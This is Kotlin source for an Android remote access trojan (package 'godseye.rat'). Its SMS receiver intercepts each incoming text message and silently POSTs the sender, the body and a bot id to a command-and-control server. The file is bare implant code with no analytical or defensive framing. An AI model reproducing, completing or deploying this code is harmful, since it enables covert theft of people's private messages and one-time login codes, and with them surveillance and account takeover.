package com.godseye.rat

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Bundle
import android.telephony.SmsMessage
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL

class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

        Config.load(ctx)
        if (!Config.ready()) return

        val bundle: Bundle = intent.extras ?: return
        val pdus = bundle.get("pdus") as? Array<*> ?: return
        val format = bundle.getString("format") ?: "3gpp"

        val sb = StringBuilder()
        var sender = ""
        for (pdu in pdus) {
            val msg = SmsMessage.createFromPdu(pdu as ByteArray, format)
            sender = msg.originatingAddress ?: ""
            sb.append(msg.messageBody ?: "")
        }

        val payload = JSONObject()
            .put("type",   "sms_live")
            .put("from",   sender)
            .put("body",   sb.toString())
            .put("ts",     System.currentTimeMillis())
            .put("bot",    Config.botId)
            .toString()

        // Fire-and-forget POST to C2 — WS may not be up yet at boot
        Thread {
            try {
                val url = URL("${Config.httpBase()}/api/bot/event")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.connectTimeout = 8_000
                conn.readTimeout = 8_000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("X-Bot-Id", Config.botId)
                conn.setRequestProperty("X-Token",  Config.tokenHash)
                val out: OutputStream = conn.outputStream
                out.write(payload.toByteArray(Charsets.UTF_8))
                out.flush()
                conn.responseCode // trigger send
                conn.disconnect()
            } catch (_: Throwable) { }
        }.start()
    }
}
